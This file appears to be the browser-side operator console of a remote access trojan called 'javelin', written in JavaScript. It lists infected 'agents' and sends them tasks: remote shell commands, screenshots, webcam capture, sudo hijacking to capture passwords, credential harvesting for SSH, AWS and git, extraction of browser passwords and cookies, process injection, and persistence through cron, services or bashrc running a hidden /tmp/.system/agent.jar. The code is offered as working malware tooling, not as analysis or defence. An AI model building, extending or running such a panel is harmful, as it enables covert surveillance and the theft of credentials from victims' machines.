class JavelinApp {
    constructor() {
        this.authToken = localStorage.getItem('javelin_token') || '';
        this.selectedBot = null;
        this.polling = false;
        this.pollInterval = null;
        this.terminalHistory = [];
        this.historyIndex = -1;

        this.init();
    }

    init() {
        this.setupEventListeners();
        this.showAuthModalIfNeeded();
        this.initTerminal();
    }

    setupEventListeners() {
        // Auth modal
        document.getElementById('btn-auth-submit').onclick = () => this.authenticate();
        document.getElementById('auth-token-input').addEventListener('keypress', (e) => {
            if (e.key === 'Enter') this.authenticate();
        });

        // Send button and terminal input
        document.getElementById('send-btn').onclick = () => this.executeTerminalCommand();
        const terminalInput = document.getElementById('terminal-input');
        terminalInput.addEventListener('keypress', (e) => {
            if (e.key === 'Enter') {
                this.executeTerminalCommand();
            } else if (e.key === 'ArrowUp') {
                e.preventDefault();
                this.navigateHistory(-1);
            } else if (e.key === 'ArrowDown') {
                e.preventDefault();
                this.navigateHistory(1);
            }
        });

        // Bottom action bar
        document.getElementById('btn-sysinfo').onclick = () => this.runQuickCommand('sysinfo', {});
        document.getElementById('btn-screenshot').onclick = () => this.runQuickCommand('screenshot', {quality: 'medium'});
        document.getElementById('btn-files').onclick = () => this.openFileModal();
        document.getElementById('btn-settings').onclick = () => this.openSettingsModal();

        // File browser modal
        document.getElementById('btn-files-list').onclick = () => this.listFiles();
        document.getElementById('btn-file-read').onclick = () => this.readFile();
        document.getElementById('file-path').addEventListener('keypress', (e) => {
            if (e.key === 'Enter') this.listFiles();
        });

        // Settings modal - Sudo controls
        document.getElementById('btn-shell-set-password').onclick = () => this.setSudoPassword();
        document.getElementById('btn-sudo-install-hijack').onclick = () => this.installSudoHijack();
        document.getElementById('btn-sudo-dump-passwords').onclick = () => this.dumpPasswords();

        // Settings modal - Session controls
        document.getElementById('btn-shell-start').onclick = () => this.startShellSession();
        document.getElementById('btn-shell-status').onclick = () => this.checkSessionStatus();
        document.getElementById('btn-shell-stop').onclick = () => this.stopShellSession();

        // Settings modal - Webcam
        document.getElementById('btn-webcam').onclick = () => this.runQuickCommand('webcam', {action: 'capture'});

        // Settings modal - Credential Harvesting
        document.getElementById('btn-harvest-ssh').onclick = () => this.harvestCredentials('ssh');
        document.getElementById('btn-harvest-aws').onclick = () => this.harvestCredentials('aws');
        document.getElementById('btn-harvest-git').onclick = () => this.harvestCredentials('git');
        document.getElementById('btn-harvest-all').onclick = () => this.harvestCredentials('all');

        // Settings modal - Browser Data
        document.getElementById('btn-browser-passwords').onclick = () => this.extractBrowserData('passwords');
        document.getElementById('btn-browser-cookies').onclick = () => this.extractBrowserData('cookies');
        document.getElementById('btn-browser-history').onclick = () => this.extractBrowserData('history');
        document.getElementById('btn-browser-all').onclick = () => this.extractBrowserData('all');

        // Settings modal - Persistence
        document.getElementById('btn-persist-cron').onclick = () => this.installPersistence('cron');
        document.getElementById('btn-persist-service').onclick = () => this.installPersistence('service');
        document.getElementById('btn-persist-bashrc').onclick = () => this.installPersistence('bashrc');
        document.getElementById('btn-persist-list').onclick = () => this.installPersistence('list');

        // Settings modal - Process Control
        document.getElementById('btn-process-list').onclick = () => this.runQuickCommand('process', {action: 'list'});
        document.getElementById('btn-process-inject').onclick = () => this.runQuickCommand('process', {action: 'inject'});

        // Auto-refresh agents
        setInterval(() => {
            if (this.authToken && !document.getElementById('agent-modal').classList.contains('visible')) {
                this.loadBots();
            }
        }, 5000);

        // Touch gestures for modals
        this.setupTouchGestures();
    }

    setupTouchGestures() {
        // Close modal on backdrop click
        document.querySelectorAll('.modal-backdrop').forEach(backdrop => {
            backdrop.addEventListener('click', (e) => {
                const modal = e.target.closest('.modal');
                if (modal) {
                    this.closeModal(modal.id);
                }
            });
        });

        // Add pull-to-refresh for agent connection
        let startY = 0;
        let pullDistance = 0;
        const terminal = document.getElementById('terminal-output');

        terminal.addEventListener('touchstart', (e) => {
            if (terminal.scrollTop === 0) {
                startY = e.touches[0].clientY;
            }
        }, { passive: true });

        terminal.addEventListener('touchmove', (e) => {
            if (startY && terminal.scrollTop === 0) {
                pullDistance = e.touches[0].clientY - startY;
                if (pullDistance > 0 && pullDistance < 100) {
                    e.preventDefault();
                    terminal.style.transform = `translateY(${pullDistance * 0.5}px)`;
                    terminal.style.opacity = Math.max(0.5, 1 - pullDistance / 200);
                }
            }
        }, { passive: false });

        terminal.addEventListener('touchend', () => {
            if (pullDistance > 50) {
                this.refreshConnection();
            }

            // Reset
            terminal.style.transform = '';
            terminal.style.opacity = '';
            startY = 0;
            pullDistance = 0;
        });
    }

    initTerminal() {
        this.writeToTerminal('[SYSTEM] javelin remote access terminal v1.0');
        this.writeToTerminal('[SYSTEM] connection established - use controls below');
        this.writeToTerminal('');
    }

    writeToTerminal(text, type = 'output') {
        const terminal = document.getElementById('terminal-output');

        if (type === 'command') {
            terminal.textContent += `${this.getPrompt()} ${text}\n`;
        } else if (type === 'system') {
            terminal.textContent += `[SYSTEM] ${text}\n`;
        } else if (type === 'error') {
            terminal.textContent += `[ERROR] ${text}\n`;
        } else {
            // Clean output - remove emoji headers and formatting for mobile
            const cleanText = text
                .replace(/^[🔐🎯📊🖥️📱📷🔑✅❌⚠️💀]+.*$/gm, '')
                .replace(/^═+$/gm, '')
                .replace(/^\s*•\s*/gm, '  ')
                .replace(/^(Directory:|Command:|Output:)\s*/gm, '')
                .trim();

            if (cleanText) {
                terminal.textContent += cleanText + '\n';
            }
        }

        this.scrollToBottom();

        // Limit terminal size for mobile performance
        const lines = terminal.textContent.split('\n');
        if (lines.length > 500) {
            terminal.textContent = lines.slice(-400).join('\n');
            this.scrollToBottom();
        }
    }

    getPrompt() {
        const agent = this.selectedBot?.name || 'target';
        return `root@${agent}:~#`;
    }

    scrollToBottom() {
        const terminal = document.getElementById('terminal-output');

        // Use RAF for smooth scrolling
        requestAnimationFrame(() => {
            terminal.scrollTop = terminal.scrollHeight;
        });
    }

    // Modal Management
    openAgentSelector() {
        this.showModal('agent-modal');
        this.loadBots(); // Refresh agent list when opened
    }

    openFileModal() {
        this.showModal('file-modal');
    }

    openSettingsModal() {
        this.showModal('settings-modal');
    }

    showModal(modalId) {
        // Close other modals first
        document.querySelectorAll('.modal.visible').forEach(modal => {
            modal.classList.remove('visible');
        });

        // Show requested modal
        const modal = document.getElementById(modalId);
        if (modal) {
            modal.classList.add('visible');

            // Focus first input if available
            const firstInput = modal.querySelector('input');
            if (firstInput) {
                setTimeout(() => firstInput.focus(), 300);
            }
        }
    }

    closeModal(modalId) {
        const modal = document.getElementById(modalId);
        if (modal) {
            modal.classList.remove('visible');
        }
    }

    // Terminal Commands
    async executeTerminalCommand() {
        const input = document.getElementById('terminal-input');
        const command = input.value.trim();

        if (!command) return;

        // Add to history
        this.terminalHistory.push(command);
        this.historyIndex = this.terminalHistory.length;

        // Show command in terminal
        this.writeToTerminal(command, 'command');

        // Clear input
        input.value = '';

        if (!this.selectedBot) {
            this.writeToTerminal('No agent selected - tap menu to select agent', 'error');
            return;
        }

        try {
            // Execute command via shell session
            const response = await this.apiCall('/tasks', {
                method: 'POST',
                body: JSON.stringify({
                    botId: this.selectedBot.id,
                    type: 'shell_session',
                    params: {
                        action: 'execute',
                        command: command
                    }
                })
            });

            // Poll for result
            this.pollForTaskResult(response.taskId, 'terminal');

        } catch (error) {
            this.writeToTerminal(`Failed to execute: ${error.message}`, 'error');
        }
    }

    navigateHistory(direction) {
        if (this.terminalHistory.length === 0) return;

        this.historyIndex += direction;

        if (this.historyIndex < 0) {
            this.historyIndex = 0;
        } else if (this.historyIndex >= this.terminalHistory.length) {
            this.historyIndex = this.terminalHistory.length;
            document.getElementById('terminal-input').value = '';
            return;
        }

        document.getElementById('terminal-input').value = this.terminalHistory[this.historyIndex] || '';
    }

    // Quick Commands
    async runQuickCommand(type, params) {
        if (!this.selectedBot) {
            this.writeToTerminal('No agent selected - tap menu to select agent', 'error');
            return;
        }

        this.writeToTerminal(`[SYSTEM] Executing ${type}...`);

        try {
            const response = await this.apiCall('/tasks', {
                method: 'POST',
                body: JSON.stringify({
                    botId: this.selectedBot.id,
                    type: type,
                    params: params
                })
            });

            this.pollForTaskResult(response.taskId, type);
        } catch (error) {
            this.writeToTerminal(`Failed: ${error.message}`, 'error');
        }
    }

    // File Operations
    async listFiles() {
        const path = document.getElementById('file-path').value.trim() || '/home';

        if (!this.selectedBot) {
            this.writeToTerminal('No agent selected', 'error');
            return;
        }

        try {
            const response = await this.apiCall('/tasks', {
                method: 'POST',
                body: JSON.stringify({
                    botId: this.selectedBot.id,
                    type: 'file',
                    params: { action: 'list', path: path }
                })
            });

            this.pollForTaskResult(response.taskId, 'output');
        } catch (error) {
            this.writeToTerminal(`Failed: ${error.message}`, 'error');
        }
    }

    async readFile() {
        const path = document.getElementById('file-path').value.trim();
        if (!path) {
            this.writeToTerminal('No file path provided', 'error');
            return;
        }

        try {
            const response = await this.apiCall('/tasks', {
                method: 'POST',
                body: JSON.stringify({
                    botId: this.selectedBot.id,
                    type: 'file',
                    params: { action: 'read', path: path }
                })
            });

            this.pollForTaskResult(response.taskId, 'output');
        } catch (error) {
            this.writeToTerminal(`Failed: ${error.message}`, 'error');
        }
    }

    // Session Management
    async startShellSession() {
        if (!this.selectedBot) return;

        try {
            await this.apiCall('/tasks', {
                method: 'POST',
                body: JSON.stringify({
                    botId: this.selectedBot.id,
                    type: 'shell_session',
                    params: { action: 'start' }
                })
            });

            this.writeToTerminal('[SYSTEM] Shell session started');
        } catch (error) {
            this.writeToTerminal(`Failed to start session: ${error.message}`, 'error');
        }
    }

    async checkSessionStatus() {
        if (!this.selectedBot) return;

        try {
            const response = await this.apiCall('/tasks', {
                method: 'POST',
                body: JSON.stringify({
                    botId: this.selectedBot.id,
                    type: 'shell_session',
                    params: { action: 'status' }
                })
            });

            this.pollForTaskResult(response.taskId, 'output');
        } catch (error) {
            this.writeToTerminal(`Failed: ${error.message}`, 'error');
        }
    }

    async stopShellSession() {
        if (!this.selectedBot) return;

        try {
            const response = await this.apiCall('/tasks', {
                method: 'POST',
                body: JSON.stringify({
                    botId: this.selectedBot.id,
                    type: 'shell_session',
                    params: { action: 'stop' }
                })
            });

            this.pollForTaskResult(response.taskId, 'output');
        } catch (error) {
            this.writeToTerminal(`Failed: ${error.message}`, 'error');
        }
    }

    // Sudo Operations
    async setSudoPassword() {
        const password = document.getElementById('sudo-password').value;
        if (!password) {
            this.writeToTerminal('No password provided', 'error');
            return;
        }

        try {
            await this.apiCall('/tasks', {
                method: 'POST',
                body: JSON.stringify({
                    botId: this.selectedBot.id,
                    type: 'shell_session',
                    params: {
                        action: 'set_password',
                        password: password
                    }
                })
            });

            this.writeToTerminal(`[SYSTEM] Sudo password set`);
            document.getElementById('sudo-password').value = '';
        } catch (error) {
            this.writeToTerminal(`Failed: ${error.message}`, 'error');
        }
    }

    async installSudoHijack() {
        if (!confirm('Install sudo hijacking? This will capture passwords.')) return;

        try {
            const response = await this.apiCall('/tasks', {
                method: 'POST',
                body: JSON.stringify({
                    botId: this.selectedBot.id,
                    type: 'sudo',
                    params: { action: 'install_hijack' }
                })
            });

            this.pollForTaskResult(response.taskId, 'output');
        } catch (error) {
            this.writeToTerminal(`Hijack failed: ${error.message}`, 'error');
        }
    }

    async dumpPasswords() {
        try {
            const response = await this.apiCall('/tasks', {
                method: 'POST',
                body: JSON.stringify({
                    botId: this.selectedBot.id,
                    type: 'sudo',
                    params: { action: 'dump_passwords' }
                })
            });

            this.pollForTaskResult(response.taskId, 'output');
        } catch (error) {
            this.writeToTerminal(`Failed: ${error.message}`, 'error');
        }
    }

    // Task Polling & Display
    async pollForTaskResult(taskId, displayType) {
        const maxAttempts = 30;
        let attempts = 0;

        const poll = async () => {
            try {
                const tasks = await this.apiCall('/admin/tasks?limit=20');
                const task = tasks.find(t => t.id === taskId);

                if (task && (task.status === 'success' || task.status === 'error')) {
                    this.displayTaskResult(task, displayType);
                    return;
                }

                attempts++;
                if (attempts < maxAttempts) {
                    setTimeout(poll, 1000);
                } else {
                    this.writeToTerminal('[ERROR] Command timed out');
                }

            } catch (error) {
                this.writeToTerminal(`[ERROR] Polling error: ${error.message}`);
            }
        };

        poll();
    }

    displayTaskResult(task, displayType) {
        if (task.status === 'error') {
            this.writeToTerminal(task.output || 'Unknown error', 'error');
            return;
        }

        if (displayType === 'terminal') {
            this.writeToTerminal(task.output);
        } else if (task.output.includes('SCREENSHOT:') || task.output.includes('WEBCAM:')) {
            this.showImageModal(task.output);
        } else {
            this.showOutputModal(task.output, displayType);
        }
    }

    showImageModal(output) {
        let base64Data, title, imgType;

        if (output.includes('SCREENSHOT:')) {
            const match = output.match(/SCREENSHOT:([^\n\s🚨]+)/);
            base64Data = match ? match[1] : null;
            title = '📸 Screenshot';
            imgType = 'png';
        } else if (output.includes('WEBCAM:')) {
            const match = output.match(/WEBCAM:([^\n\s🚨]+)/);
            base64Data = match ? match[1] : null;
            title = '📷 Webcam Photo';
            imgType = 'jpeg';
        }

        if (base64Data) {
            document.getElementById('image-title').textContent = title;

            const modalImg = document.getElementById('modal-image');
            modalImg.src = `data:image/${imgType};base64,${base64Data}`;

            this.showModal('image-modal');
        } else {
            this.writeToTerminal('[ERROR] Failed to extract image data');
        }
    }

    showOutputModal(output, type) {
        const titles = {
            'sysinfo': '📊 System Information',
            'file': '📂 File Operations',
            'output': '📋 Command Output'
        };

        document.getElementById('output-title').textContent = titles[type] || '📋 Output';

        // Format output for mobile
        let formattedOutput = output;

        // Format system info
        if (type === 'sysinfo' && output.includes('{')) {
            try {
                const jsonMatch = output.match(/(\{.*\})/s);
                if (jsonMatch) {
                    const sysInfo = JSON.parse(jsonMatch[1]);
                    formattedOutput = `HOSTNAME: ${sysInfo.hostname}
OS: ${sysInfo.os} ${sysInfo.osVersion}
ARCH: ${sysInfo.osArch}
USER: ${sysInfo.user}
HOME: ${sysInfo.userHome}
JAVA: ${sysInfo.javaVersion}
PROCESSORS: ${sysInfo.processors}
MEMORY: ${(sysInfo.maxMemory / (1024*1024*1024)).toFixed(1)} GB max
LOAD: ${sysInfo.loadAverage}

TOP PROCESSES:
${sysInfo.topProcesses?.map(p => `PID ${p.pid}: ${p.command || 'N/A'}`).join('\n') || 'N/A'}`;
                }
            } catch (e) {
                // Keep original output
            }
        } else if (type === 'file' && (output.includes('[DIR]') || output.includes('[FILE]'))) {
            // Format file listing
            const cleaned = output
                .replace(/^[🔍📁📋🎯]+.*$/gm, '')
                .replace(/^═+$/gm, '')
                .replace(/Directory:\s*/g, '')
                .trim();

            const entries = cleaned.split('\n')
                .filter(line => line.trim() && (line.includes('[DIR]') || line.includes('[FILE]')))
                .map(line => {
                    const match = line.match(/\[(DIR|FILE)\]\s*-?\s*(.+)/);
                    if (match) {
                        const [, type, info] = match;
                        const icon = type === 'DIR' ? '📂' : '📄';
                        return `${icon} ${info.trim()}`;
                    }
                    return line.trim();
                })
                .join('\n');

            formattedOutput = entries || cleaned;
        }

        // Clean final output
        formattedOutput = formattedOutput
            .replace(/^[🔐🎯📊🖥️📱📷🔑✅❌⚠️💀]+.*$/gm, '')
            .replace(/^═+$/gm, '')
            .trim();

        document.getElementById('modal-output').textContent = formattedOutput;
        this.showModal('output-modal');
    }

    // Agent Management
    async loadBots() {
        try {
            const bots = await this.apiCall('/admin/bots');
            this.renderBots(bots);
        } catch (error) {
            console.error('Failed to load bots:', error);
        }
    }

    renderBots(bots) {
        const container = document.getElementById('bot-list');

        if (bots.length === 0) {
            container.innerHTML = '<div class="loading">No agents connected</div>';
            return;
        }

        container.innerHTML = bots.map(bot => `
            <div class="agent-card ${this.selectedBot?.id === bot.id ? 'selected' : ''}"
                 onclick="app.selectBot('${bot.id}', '${bot.userName}', '${bot.os}')">
                <h4>${bot.userName}@${bot.os}</h4>
                <div class="meta">
                    ${bot.id.substring(0, 12)}... • ${bot.status} • ${bot.lastSeenAgo}
                </div>
            </div>
        `).join('');
    }

    selectBot(botId, userName, os) {
        this.selectedBot = {
            id: botId,
            name: `${userName}@${os}`,
            userName: userName,
            os: os
        };

        // Update header
        document.getElementById('selected-agent').textContent = `${userName}@${os}`;

        // Update agent cards
        document.querySelectorAll('.agent-card').forEach(card => {
            card.classList.remove('selected');
        });

        const selectedCard = Array.from(document.querySelectorAll('.agent-card')).find(card =>
            card.onclick.toString().includes(botId)
        );

        if (selectedCard) {
            selectedCard.classList.add('selected');
        }

        // Close agent modal
        this.closeModal('agent-modal');

        this.writeToTerminal(`[SYSTEM] Connected to ${userName}@${os}`);
    }

    // Connection Management
    refreshConnection() {
        this.writeToTerminal('[SYSTEM] Refreshing connection...');
        this.loadBots();
    }

    updateConnectionStatus(status) {
        const statusEl = document.getElementById('connection-status');
        statusEl.className = `connection-status ${status}`;
        statusEl.textContent = status;
    }

    // Authentication
    showAuthModalIfNeeded() {
        if (!this.authToken) {
            this.showModal('auth-modal');
        } else {
            this.startApp();
        }
    }

    authenticate() {
        const token = document.getElementById('auth-token-input').value.trim();
        if (!token) {
            alert('Please enter a token');
            return;
        }

        this.authToken = token;
        localStorage.setItem('javelin_token', token);
        this.closeModal('auth-modal');
        this.startApp();
    }

    async startApp() {
        this.updateConnectionStatus('connecting');

        try {
            await this.loadBots();
            this.updateConnectionStatus('online');
            this.startPolling();

            // Focus terminal input
            setTimeout(() => {
                document.getElementById('terminal-input').focus();
            }, 500);

        } catch (error) {
            console.error('Failed to start app:', error);
            this.updateConnectionStatus('offline');

            if (error.status === 401) {
                this.authToken = '';
                localStorage.removeItem('javelin_token');
                this.showAuthModalIfNeeded();
            }
        }
    }

    startPolling() {
        if (this.pollInterval) return;

        this.pollInterval = setInterval(() => {
            if (!document.querySelector('.modal.visible')) {
                this.loadBots();
            }
        }, 10000);
    }

    // API Helper
    async apiCall(endpoint, options = {}) {
        const url = `/api${endpoint}`;
        const config = {
            headers: {
                'Authorization': `Bearer ${this.authToken}`,
                'Content-Type': 'application/json',
                ...options.headers
            },
            ...options
        };

        const response = await fetch(url, config);

        if (!response.ok) {
            const error = new Error(`HTTP ${response.status}: ${response.statusText}`);
            error.status = response.status;
            throw error;
        }

        return response.json();
    }

    // Credential Harvesting
    async harvestCredentials(type) {
        this.showStatus('Harvesting credentials...', 'warning');

        try {
            const response = await this.apiCall('/tasks', {
                method: 'POST',
                body: JSON.stringify({
                    botId: this.selectedBot.id,
                    type: 'credential',
                    params: { action: type }
                })
            });

            this.showStatus('Credential harvesting initiated...', 'success');
            this.closeModal('settings-modal');

            // Poll for results
            setTimeout(() => this.pollTaskResults(response.taskId), 2000);

        } catch (error) {
            this.showStatus('Failed to harvest credentials: ' + error.message, 'error');
        }
    }

    // Browser Data Extraction
    async extractBrowserData(action) {
        this.showStatus('Extracting browser data...', 'warning');

        try {
            const response = await this.apiCall('/tasks', {
                method: 'POST',
                body: JSON.stringify({
                    botId: this.selectedBot.id,
                    type: 'browser',
                    params: { action: action }
                })
            });

            this.showStatus('Browser extraction initiated...', 'success');
            this.closeModal('settings-modal');

            setTimeout(() => this.pollTaskResults(response.taskId), 2000);

        } catch (error) {
            this.showStatus('Failed to extract browser data: ' + error.message, 'error');
        }
    }

    // Persistence Installation
    async installPersistence(method) {
        if (method === 'list') {
            this.runQuickCommand('persistence', {action: 'list'});
            return;
        }

        this.showStatus('Installing persistence...', 'warning');

        try {
            const payload = 'java -jar /tmp/.system/agent.jar';
            const response = await this.apiCall('/tasks', {
                method: 'POST',
                body: JSON.stringify({
                    botId: this.selectedBot.id,
                    type: 'persistence',
                    params: {
                        action: method,
                        payload: payload
                    }
                })
            });

            this.showStatus('Persistence installation initiated...', 'success');
            this.closeModal('settings-modal');

            setTimeout(() => this.pollTaskResults(response.taskId), 2000);

        } catch (error) {
            this.showStatus('Failed to install persistence: ' + error.message, 'error');
        }
    }

    // Poll for task results
    async pollTaskResults(taskId) {
        let attempts = 0;
        const maxAttempts = 10;

        const checkTask = async () => {
            try {
                const tasks = await this.apiCall('/admin/tasks');
                const task = tasks.find(t => t.id === taskId);

                if (task && task.completed) {
                    if (task.output) {
                        this.writeToTerminal(task.output, 'response');

                        // Handle special outputs (images, etc)
                        if (task.output.includes('SCREENSHOT_DATA:')) {
                            this.handleScreenshotResult(task.output);
                        }
                        if (task.output.includes('WEBCAM_DATA:')) {
                            this.handleWebcamResult(task.output);
                        }
                    }
                    return;
                }

                attempts++;
                if (attempts < maxAttempts) {
                    setTimeout(checkTask, 1000);
                } else {
                    this.writeToTerminal('Task timeout - check manually', 'error');
                }
            } catch (error) {
                console.error('Failed to poll task results:', error);
            }
        };

        checkTask();
    }
}

// Initialize app
let app;
document.addEventListener('DOMContentLoaded', () => {
    app = new JavelinApp();
});